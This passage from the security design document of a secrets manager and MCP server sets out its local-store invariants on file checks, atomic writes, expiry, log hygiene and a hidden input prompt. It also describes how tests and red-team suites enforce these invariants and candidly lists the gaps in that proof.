- A private directory that cannot be opened or created (no permission, a full
  disk), and too many open files, also make the store unavailable, with a text
  of its own: it never says then that the directory is not private or that an
  entry is damaged, which could lead the user to delete good secrets.
- A missing directory (or its missing parent) is created 0700, but only
  inside a directory that passes the same check.
- The directory is also checked when the store is opened: `secrets mcp`
  then refuses to start (one line of fixed text, exit 78, S1); a store
  command prints the same line and exits 1.

**Proof:** unit (`src/provider/local/LocalStore.test.ts`; where the directory
is, `src/cli/layers.test.ts`); integration on Bun
(`src/provider/local/LocalStore.bun.test.ts`); e2e, the server and
`secrets list` on a directory that is not private, and a directory replaced
by a symbolic link while the server runs (`test/e2e/local-store.test.ts`);
redteam-core (`test/redteam/core/localstore.redteam.test.ts`).

#### T2 — Entry files are checked before they are read

An entry is opened `O_RDONLY|O_NOFOLLOW|O_NONBLOCK` and must be a regular
file owned by the user, mode 0600, link count 1, at most 1 MiB.

- Anything else (a symbolic link, a FIFO, a device, a hard link, loose
  permissions) makes it unusable: listed `unusable: true`, refused at `run`,
  replaced only by an approved overwrite, deleted only by `secrets remove`.
- It is never chmodded or otherwise repaired.

**Proof:** unit (`src/provider/local/LocalStore.test.ts`); integration on Bun,
with a FIFO and a hard link (`src/provider/local/LocalStore.bun.test.ts`);
e2e, hostile entries seen by the real server
(`test/e2e/local-store.test.ts`); redteam-core
(`test/redteam/core/localstore.redteam.test.ts`); redteam-mcp, planted
entries seen through the agent's tools
(`test/redteam/mcp/storage.redteam.test.ts`).

#### T3 — Writes are atomic

A write creates a new 0600 file `O_CREAT|O_EXCL|O_NOFOLLOW`, writes and
`fsync`s it, renames it into place and `fsync`s the directory, under the
per-user lock (X6).

- A reader sees the old entry or the new one, never part of one.
- A write that fails before the rename (a full disk, say) leaves the old
  entry untouched, removes its temporary file and fails with fixed text
  saying nothing was changed.
- A write whose rename succeeded but whose directory `fsync` failed has
  replaced the entry. It fails (`store-failed`) with fixed text that says
  so, never that nothing was changed: `the local store wrote the change but
  could not confirm that it is saved to disk; a crash now could undo it`.
- A temporary file left by a crash is removed by the next sweep (T4: when a
  server starts, every 10 minutes while it runs, and at the start of every
  store command).

**Proof:** unit, with injected failures
(`src/provider/local/LocalStore.test.ts`); integration on Bun
(`src/provider/local/LocalStore.bun.test.ts`); e2e, the sweep at a server's
start (`test/e2e/local-store.test.ts`) and in `secrets list`
(`test/e2e/cli.test.ts`); redteam-core
(`test/redteam/core/localstore.redteam.test.ts`).

#### T4 — Every entry expires

Every entry has `createdAt` and `expiresAt`, with a lifetime from 60 seconds
to 7 days (default 24 hours). There is no entry that does not expire.

- An entry whose lifetime is outside those bounds, or created more than 5
  minutes in the future by the clock, is unusable (T2's handling).
- An entry whose `expiresAt` has passed is treated as absent: not listed, not
  found, refused at `run` (`SecretExpired`), and deleted when seen.
- A sweep deletes expired entries (and T3's leftover temporary files): when
  a server starts, every 10 minutes while it runs, and once at the start of
  every `secrets add`, `list` and `remove`, under the per-user lock like
  every store call. A failed sweep is logged with fixed text and never fails
  the command.
- Overwriting sets a new lifetime, which the user chooses again. There is no
  renewal without typing the value again.

**Proof:** unit (`src/provider/local/format.test.ts`;
`src/provider/local/LocalStore.test.ts`, `src/provider/Registry.test.ts`
and `src/mcp/run.test.ts`, with `TestClock`; the bounds and the default,
`src/domain/limits.test.ts`, `src/domain/storage.test.ts`,
`src/cli/config.test.ts`; the sweep's schedule, `src/cli/layers.test.ts`;
`--ttl`, `src/cli/commands/add.test.ts`; the expiry section of the provider
contract `test/support/provider-contract.ts`); integration on Bun
(`src/provider/local/LocalStore.bun.test.ts`); e2e, with an entry expiring
while the prompt is open (`test/e2e/run-prompt.test.ts`,
`test/e2e/local-store.test.ts`), `--ttl` and the sweep in `secrets list`
(`test/e2e/cli.test.ts`), and a planted expired entry swept at start
(`test/e2e/local-store.test.ts`); redteam-core, out-of-range lifetimes and
a clock set back (`test/redteam/core/localstore.redteam.test.ts`);
redteam-mcp (`test/redteam/mcp/storage.redteam.test.ts`).

#### T5 — No value in names, logs or errors

File names are the lowercase hex of the secret's name plus `.secret`, or
`.tmp-` plus 32 random hex characters; so `NPM` and `npm` are different files
even on a case-insensitive file system. Only a file with exactly that name is
the entry: where the file system ignores letter case (macOS), a file named in
upper-case hex is found by no call (it is not listed, and `exists`, `resolve`
and `remove` say the secret is absent without opening it).

- Logs carry counts and fixed text.
- Decoding failures are a fixed `corrupt`, never a quoted input.

**Proof:** unit (`src/provider/local/format.test.ts`,
`src/provider/local/LocalStore.test.ts`: "T5: where the file system ignores
letter case, a file named in upper-case hex is not the entry: not listed,
absent to exists, resolve and remove, and left in place", which imitates such
a file system on Linux; CI on macOS runs the store on a real one);
integration on Bun
(`src/provider/local/LocalStore.bun.test.ts`); e2e, the canary scan
(`test/e2e/local-store.test.ts`, whose tests are titled by the invariants
they exercise, not T5); redteam-core
(`test/redteam/core/localstore.redteam.test.ts`); redteam-mcp
(`test/redteam/mcp/storage.redteam.test.ts`).

#### T6 — Bounded

At most 256 entries, a header of at most 16 KiB, an entry of at most 1 MiB,
all checked before anything is allocated. A store directory holding more
than 512 files named like entries makes the store unavailable; other files
are ignored.

**Proof:** unit (`src/provider/local/format.test.ts`,
`src/provider/local/LocalStore.test.ts`); e2e, an oversized entry
(`test/e2e/local-store.test.ts`); redteam-core
(`test/redteam/core/localstore.redteam.test.ts`).

#### T7 — An entry must agree with itself

The header's name must equal the name in its file name, the body's revision
the header's, and the body's fields the header's fields, each object with
exactly its keys; otherwise the entry is unusable. A file holding another
secret's content under this secret's name is therefore never used.

**Proof:** unit (`src/provider/local/format.test.ts`,
`src/provider/local/LocalStore.test.ts`, and `src/mcp/run.test.ts` for the
refusal at `run`); e2e, another secret's entry under a name
(`test/e2e/local-store.test.ts`); redteam-core
(`test/redteam/core/localstore.redteam.test.ts`); redteam-mcp
(`test/redteam/mcp/storage.redteam.test.ts`).

#### T8 — Deletion is `unlink`

Removing or expiring an entry unlinks its file and `fsync`s the directory.
Nothing is overwritten first: on journaling and copy-on-write file systems
and SSDs that would not erase the old bytes, and the documentation says so
([What this does not protect](#what-this-does-not-protect)).

- A removal whose unlink failed says nothing was changed. One whose unlink
  succeeded but whose directory `fsync` failed fails (`store-failed`) with
  fixed text that says so: `the local store removed the secret but could
  not confirm that the removal is saved to disk; a crash now could bring it
  back`.
- Removing a symbolic-link entry removes the link, never what it points to.

**Proof:** unit (`src/provider/local/LocalStore.test.ts`); redteam-core
(`test/redteam/core/localstore.redteam.test.ts`); redteam-process, through
`secrets remove` (`test/redteam/process/localstore.redteam.test.ts`).

#### T9 — The command line never takes or prints a value except through a hidden prompt

`secrets add` reads values only from a hidden terminal prompt and refuses
when stdin or stdout is not a terminal. No command takes a value from an
argument or the environment, and none prints one.

- `secrets list` prints names, stores, fields (secret or not) and expiries,
  for whichever stores are enabled (1Password alone too), as printable ASCII
  only. Its first line names the stores it read; each store it could not read
  is one line of fixed text on stderr, and the exit code is then 1 (P5).
  `secrets add` and `secrets remove` need the local store enabled.
- Overwriting with `secrets add` needs a confirmation whose default is No,
  and is refused when another store has the name (P5).
- `secrets add` ends by saying until when the entry is kept. When the store
  is in a runtime directory (T1), it adds `The system may delete it earlier,
  when you log out or restart.`: may, since a logout does not always do it.
- `secrets remove` works on the local store only and needs a confirmation
  whose default is No.
- The commands run the same hardening as the server and take the per-user
  lock (X6). One that waits for it longer than a second says so on stderr, in
  one line of fixed text that names neither the running command nor a secret.
  It ends when its first store call has waited in vain.
- A wrong invocation of any command (the root and its flags, `secrets mcp`,
  a store command) is described by kind with fixed text, never by quoting
  the argument: a value typed as an argument is never printed back. A store
  command then exits 64; the root and `secrets mcp` exit 1.
- The hidden prompt takes only plain text. Backspace and Ctrl-U edit, and
  Enter (CR or LF) submits. Anything else (a control character, a key that
  carries no text such as an arrow key or a piece of an escape sequence, any
  other Ctrl key, any Meta key) marks the value invalid: Enter then shows
  fixed text and the user types it again. What is stored is exactly what was
  typed, or nothing; no character is silently dropped. What it writes to the
  terminal does not depend on the value, not even on its length.
- Without `--multiline` a value is one line. A pasted line break arrives as
  Enter, so on every Enter the prompt first waits 250 ms and takes off its
  queue whatever came after the Enter. More line breaks only (a pasted CR
  LF, a trailing empty line) are dropped. Anything else means the value had
  more than one line: `secrets add` stores nothing, changes nothing (an
  existing entry stays as it was), asks nothing more, and exits 1 with
  `secrets: the value had more than one line, so nothing was stored; to
  store a value of several lines use: secrets add NAME --multiline` (`NAME`
  literally: arguments are never echoed). This holds whatever the first line
  was (also one the prompt would refuse), so no later line of a paste
  becomes a value or an answer. The check is about timing; its limits are
  under "What this does not protect".
- With `--multiline` every value prompt of the run takes several lines: its
  line, `? Value for NAME (several lines; typing is not shown; finish with
  Ctrl-D) > `, is written once, and nothing else until the value ends, so
  the output does not depend on the value, not even on its number of lines.
  Enter (CR or LF; a CR LF counts once) adds a line break, a tab is text,
  Backspace removes the last character (a line break too), Ctrl-U clears,
  Ctrl-D ends the value, Ctrl-C and Esc cancel (exit 130, nothing stored).
  Any other control key or escape piece marks the value invalid; Ctrl-D
  then shows the fixed text and the value starts again. There is no timing
  check. The value is put in canonical form (`src/domain/lines.ts`: LF line
  endings, one final LF; a value that turns out single-line is stored as
  one) before it is checked and stored. The success line is the same as
  for any value. `--multiline` given twice or with a value is a usage error
  (64).
- `secrets add` puts the terminal in raw mode (no echo; Ctrl-C, Ctrl-\ and
  Ctrl-Z still signal) as soon as start-up knows the command is `add`, and
  discards all input typed ahead just before its first prompt, so nothing
  typed earlier answers a prompt (`src/process/terminal.ts`). Between
  prompts nothing else is discarded. After its last prompt the terminal
  stays in raw mode with its input read and dropped (no echo; Ctrl-C a
  signal again) until the command ends.
- When `secrets add` or `secrets remove` exits, in any way that runs exit
  handlers (done, refused, cancelled, a signal `startup.ts` handles, a
  crash), input still queued on the terminal is discarded (`tcflush`), so
  the shell never reads the rest of a paste as a command. Not on SIGKILL,
  and not input that reaches the terminal after the process has exited.
- The terminal check keeps values out of arguments, pipes and shell history;
  it is not a barrier against a program that fakes a terminal.

**Proof:** unit (`src/cli/commands/add.test.ts`,
`src/cli/commands/list.test.ts`, `src/cli/commands/text.test.ts`,
`src/cli/commands/waiting.test.ts`); e2e, on
pipes and on a pseudo-terminal
(`test/e2e/cli.test.ts`, and the commands against a running server,
`test/e2e/local-store.test.ts`); redteam-process, on a pseudo-terminal: the
echo of refused arguments, type-ahead, control characters, signals in the
middle of a value, escapes in `secrets list`
(`test/redteam/process/localstore.redteam.test.ts`).

Values of several lines with `--multiline`: e2e on a pseudo-terminal
(`test/e2e/cli.test.ts`: "T9: a pasted value of several lines (CR), ended
with Ctrl-D, is stored in canonical form (LF, one final LF); no line
reaches the terminal, stderr or the shell; echo is off while typing and
back on after", and the same for (LF) and (CR LF); "T9: what the multi-line
prompt writes does not depend on the value: a value of 2 lines and one of 8
lines give the same bytes up to the success line"; "T9: a control key in a
multi-line value makes Ctrl-D show fixed text and ask again; the value
typed then is stored, the first one nowhere"; "T9: Ctrl-C at a multi-line
prompt cancels (130): nothing is stored and no line reaches the terminal or
the shell", and the same for Esc; "T9: --multiline given twice, or with a
value, is refused (64) before anything is asked, never quoting the value";
`test/e2e/local-store.test.ts`: "T9 X2 S7: secrets add --multiline stores a
pasted value of several lines where the running server runs it: the child
gets it canonical; secrets list and secrets_list do not say it has several
lines"); unit (`src/cli/commands/add.test.ts`: "T9: Enter (CR, LF, or a CR
LF once) adds a line break, Ctrl-D ends the value, and it is stored
canonical: LF line endings, one final LF", "T9: what the multi-line prompt
writes does not depend on the value, not even on its number of lines: the
prompt line once, then one line break", "T9: the value is checked in
canonical form; a control key or a refused value is reported at Ctrl-D with
fixed text and the value starts again", "T9: Ctrl-C and Esc cancel the
multi-line prompt; nothing is returned", "T9: the line-break timing check
does not apply to a multi-line prompt: Enter never waits", "T9: add
--multiline stores each field's value in canonical form, asks every field
with the multi-line prompt, and prints the same success line (never a line
count)"; `src/domain/lines.test.ts`).

Values of more than one line without `--multiline`, and input left on the
terminal: e2e on a pseudo-terminal whose input still queued after the
command exits is read back (`test/e2e/cli.test.ts`: "T9: a pasted value of
three lines (CR) is refused (1) with fixed text; nothing is stored, and no
line reaches the terminal, stderr or the shell", and the same for (LF) and
(CR LF); "T9: a paste whose
later lines arrive a moment after the first line break is refused just the
same"; "T9: with --field a --field b, the second line never becomes field b
or answers its question; nothing is stored"; "I6 T9: replacing an existing
secret with a pasted value of more than one line is refused; the old entry
is untouched"; "T9: a single-line value pasted with one trailing line break
(CR) is stored as it is", and the same for (LF) and (CR LF); "T9: input left unread when add or remove ends
(declined, cancelled) is discarded, never left for the shell"; "T9 X6: what
is typed while add waits for the lock after its last prompt is not echoed,
answers nothing and never reaches the shell; the value is stored"; "T9 X6:
Ctrl-C while add waits for the lock after its last prompt is a signal:
nothing is stored and the terminal echoes again"; "T9 X6: a line typed while
remove waits for the lock after its confirmation, which nothing reads, is
discarded at exit, never left for the shell"); unit
(`src/cli/commands/add.test.ts`: "T9: what follows a line break counts by
kind: line breaks are nothing, a quit key alone is quit, anything else is
more", "T9: a pasted value of three lines (CR, LF or CR LF) ends the prompt
without a value; what it writes is what it writes for a value", "T9: a first
line the prompt would refuse (too short, a control character) does not let
the second line through", "T9: one value followed by line breaks only (a
trailing CR LF, an empty line) is the value; Enter then Ctrl-C quits", "T9: a
line arriving within the window after a line break is seen, one arriving
after it is not (the documented timing limit)", "T9: a pasted value of more
than one line is refused (1) with fixed text; nothing is stored, no later
field is asked for, and an existing entry is untouched", "T9: the refusal
of a value of more than one line is fixed text that names --multiline,
never the user's NAME").

## How the tests enforce this

[testing.md](testing.md) has the details; the principles are:

- **Canaries.** Every test secret is a unique high-entropy canary. The e2e
  harness records every byte the server writes (stdout transport and stderr)
  and every `secret_submit` the client sent (I12), and fails the test if a
  canary, or any encoding of it the scanner knows, appears. This check runs after every e2e test, including ones that are not
  "about" secrecy. Fixtures that leak on purpose prove the check fails when it
  should.
- **Independent client.** E2E tests drive the server with the official
  clients, not Effect's own, so a bug shared by both ends of one
  implementation cannot hide: `@modelcontextprotocol/sdk` for the revisions
  with a session, and `@modelcontextprotocol/client` for 2026-07-28. The e2e
  and MCP red-team suites run once with each.
- **The shipped artifact.** The e2e suite runs against the compiled binary,
  not only the source entrypoint. Modules whose platform code differs between
  Node (tests) and Bun (the binary) run their behavioural suites on both.
- **Provider contract.** One shared test suite runs against every provider:
  in-memory, the local store, 1Password via a fake `op`, and 1Password via
  the real `op` (opt-in, needs an account). What needs none is checked by an
  opt-in test of its own ([testing.md](testing.md#a-real-op-without-an-account)).
- **Adversarial tests.** `test/redteam/` holds attacks on each area, organised
  by invariant and titled by what holds when the test passes. Each file's
  header records who wrote it: an independent reviewer attacking the code,
  except where the header names parts the code's author wrote or changed
  (the link section of `provider.redteam.test.ts`; two re-expressed tests in
  the `links.redteam.test.ts` files; all of
  `mcp/requeststate.redteam.test.ts`). In the three local-store files
  (`core/localstore.redteam.test.ts`, `mcp/storage.redteam.test.ts`,
  `process/localstore.redteam.test.ts`, with
  `core/support-localstore.ts`, the reviewer's own entry encoder), the
  tests that first recorded defects (in the `core` and `process` files) were
  turned into plain tests by the code's author together with the fixes, and
  the author rewrote the assertions of two of them (T3's directory `fsync`,
  T9's type-ahead window); those two files' headers say so. They run as part of
  `bun run verify`, the
  process and MCP suites also against the compiled binary. Repeat an
  independent review before a release.

## Known gaps in the proof

- Nothing has been run against a 1Password account: no item was ever listed,
  created or edited there, and no approval in the 1Password app was seen. The
  live contract suite (`SECRETS_LIVE_OP=1`) exists for that. Without an
  account, `op` 2.44.0 and 2.32.0 were compared with what the provider and the
  fake `op` assume ([design.md, 7.4](design.md#74-unverified-against-a-real-op)),
  and an opt-in test repeats part of it (`SECRETS_REAL_OP`,
  `src/provider/onepassword/OpCli.real.test.ts`).
- C4 in 1Password rests on the `version` of an item being the same in
  `op item list` and `op item get`, and changing with every edit. That is
  unverified. Were they different, every run would be refused; were a listing
  without versions, the approval would be bound to the item's ID alone.
- Values of several lines in 1Password are proven only against the fake
  `op` (`src/provider/onepassword/OnePassword.test.ts`: "S6 I9: a canonical
  value of several lines goes to op only on stdin, in the JSON template
  with its LF bytes, never in argv; resolve returns it byte for byte", "L4
  I9: an item made elsewhere, or the target of a link, whose field has CR LF
  line endings or no final line break is resolved as it is, never
  rewritten"). A real `op` gives such a value back as it is; that it stores
  one with its line breaks is unverified. The 1Password app shows a concealed field on one line and
  may flatten its line breaks when the field is edited there.
- `secrets` ran in one real MCP client, Claude Code 2.1.357 on Linux, with a
  scripted model (approving, declining, Esc, quitting while a command ran, and
  storing by link), and in no other client. The manual test by a person with a
  live model is still to be done.
- How a client cuts off an approval form was measured for one: Claude Code
  2.1.357, in a virtual terminal. The tests emulate those rules
  (`test/support/claude-dialog.ts`, C3); how they apply at widths other than 80
  columns is assumed, not measured, and another version may differ. That Codex
  CLI wraps a form and crops its end is read from its source. Whether clients
  render Markdown in a form, and how hosts treat `_meta`, are unverified.
- How a client brings an answer back in MCP 2026-07-28 was recorded for one,
  Claude Code 2.1.357, with a stand-in server: it asks for that revision first
  and falls back to an older one, shows the same dialog in both, and sends the
  call again with the same tool and arguments, whatever the user answered. For
  the link to a form it does so only when the user says that they are done. What
  other clients do is unverified, also whether one hands the question of an
  App's own call (L1) to the user, as the revision has it, or to the App.
- The attack that C6's gate stops is reproduced on Linux only. On macOS the
  gate is the same code, but a process that calls `setsid` survives the run
  (X5) and could answer a later prompt.
- No real MCP Apps host has been used: token delivery through `_meta`, app-only
  tool visibility, and whether the host shows the form in a secure context (I12
  needs WebCrypto) are unverified. The 45-second wait for the link's form is
  unverified against the tool-call timeouts of clients other than Claude Code.
  The kind of frame does
  not matter for WebCrypto: under a secure top page Chromium, Firefox and
  WebKit have it in a sandboxed frame with and without `allow-same-origin`,
  through `srcdoc`, and nested in a proxy's frame through `srcdoc` or
  `document.write`.
- CI (`bun run verify`) passes in full on GitHub's Linux and macOS runners
  (first on run 47740331804). macOS is covered only there: there has been no
  manual test on a Mac, the Linux-only checks (the descendant sweep,
  `/proc`) are skipped on it, and its `ptrace` protection stays best effort.
- The release workflow has run once, for an early 1Password-only build
  whose release was later withdrawn (there is no release now): all four
  binaries were built, the macOS ones signed ad hoc with the hardened
  runtime, and each one smoke-tested on its own platform (it starts, answers
  an MCP handshake and ignores `.env` and `bunfig.toml`, P6). `install.sh`
  was run against that release, while it was published, on Linux x64 only;
  on macOS it has run only against the test suite's fake release. The
  binaries are not notarized.
- The leak scanner lags the masker for JSON escapes other than JavaScript's
  (Go, Python and PHP styles, every character escaped) and for line-wrapped
  base64 and hex; the masker's own tests cover those.
- That `op daemon` is gone after every call was seen once with `op` 2.44.0
  under the compiled server, on Linux; the tests use a stand-in for it. On
  macOS, where nothing stops it, whether an approved command can read the
  environment it was started with is unchecked.
- The per-user lock is tamper-proof only on a runtime directory in a
  root-owned parent (`/run/user/<uid>`). The fallback directory (macOS, or no
  runtime directory) can be renamed by a same-user process. Any same-user
  process can hold the lock and deny service. The local store sits inside
  that directory (T1), so it shares these limits.
- When the directory is replaced (X6), an operation that was running and one
  that a server started just then begins can overlap until the first server
  looks again (50 ms) and has stopped its own (SIGTERM at once, SIGKILL 200 ms
  later); longer when the machine gives it no time. A same-user
  process, an approved command included, can bring that about: it cannot
  replace `/run/user/<uid>`, but can change its mode, which makes it unsuitable
  for a server started then. One that ran before still waits.
- The lock directory is `$XDG_RUNTIME_DIR` when that is a private directory,
  and only then `/run/user/<uid>`. Two servers started with different
  `XDG_RUNTIME_DIR` values (or one with it unset and one with it set
  elsewhere) lock different directories, so X6's ordering does not hold
  between them, and they keep their local stores in different directories:
  a secret saved through one is not listed by the other. The same holds for
  a terminal and an MCP client: `secrets add` in a terminal whose
  `XDG_RUNTIME_DIR` differs from the client's uses another store and
  another lock. The terminal also needs the same `SECRETS_PROVIDERS` as the
  client's configuration (the commands read their settings from the
  terminal's environment). This is not fixed.
- A `secret_request` for a name that differs from an existing one only in
  letter case is treated as a new request: the registry's lookup
  (`find`) matches the exact name unless two stores hold it. The form is
  shown, and the store refuses the submit (`SecretAlreadyExists`, P5), so
  the user typed the value for nothing.
- The local store checks its directory (T1), then opens each entry by its
  path, not relative to the checked directory descriptor: `node:fs` has no
  `openat`. A same-user process that swaps the directory between the check
  and the open (a rename, then a symbolic link or another directory in its
  place) can make one operation read or write a file elsewhere. The entry's
  own checks (T2: owner, mode 0600, one link, `O_NOFOLLOW` on the last
  component) still apply, and the directory is checked again after reading,
  which catches a swap that is still in place, not one undone in between.
  Same-user processes are out of scope anyway (they can read the store
  directly).
- Values are zeroed only where they are bytes. The local store zeroes the
  buffers it reads and writes (S6), but the strings decoded from them, the
  `Redacted` values, and every string a value passes through in JavaScript
  (the form, `secrets add`'s prompt, the runner's environment) cannot be
  zeroed and stay in memory until collected.
- `secrets mcp`'s report of a defect (`secrets: internal error; shutting
  down`, exit 70, S1) is tested in-process (`src/cli/serverEnd.test.ts`),
  not through a real server: no input is known that makes the real server
  hit a defect.
- macOS code paths run only in CI, and some not even there. The
  pseudo-terminal tests of the commands are Linux only, so `secrets add`'s
  terminal handling on macOS (the termios constants and struct offsets in
  `src/process/native.ts`, used by `src/process/terminal.ts`) is not run by
  any test: it is unverified.
- Both forms are tested in Playwright's current Firefox and WebKit
  (`src/ui/engines.browser.test.ts`), not in Safari itself, and in no browser
  as old as the oldest the user documentation names.
- The local store has had no manual test: on Linux it ran in the test
  suite and under Claude Code with a scripted model, on macOS only in CI. Its
  file checks
  (`O_NOFOLLOW`, `O_NONBLOCK`, owner, mode, link count) on macOS, and whether
  a write survives a power loss there (macOS's `fsync` does not flush the
  drive's cache), are unverified by hand.
- Bun runtime downloads are pinned by SHA-256 taken from Bun's release
  checksums file; its GPG signature was not checked.
- Links have not been used with a 1Password account: that a link tag of up to
  450 characters round-trips through `--tags` and `item list` (a tag cut
  short is refused, not misread, L3); the wording of `item list` for a vault
  a service account cannot reach; `item create` with no fields; and which
  vault `op` takes for a name in another letter case (an item of any other
  vault than the one asked for refuses the listing, P1). We match item titles
  and field labels exactly: users should copy a reference with 1Password's
  "Copy Secret Reference".
- How real clients show the link approval is unverified.
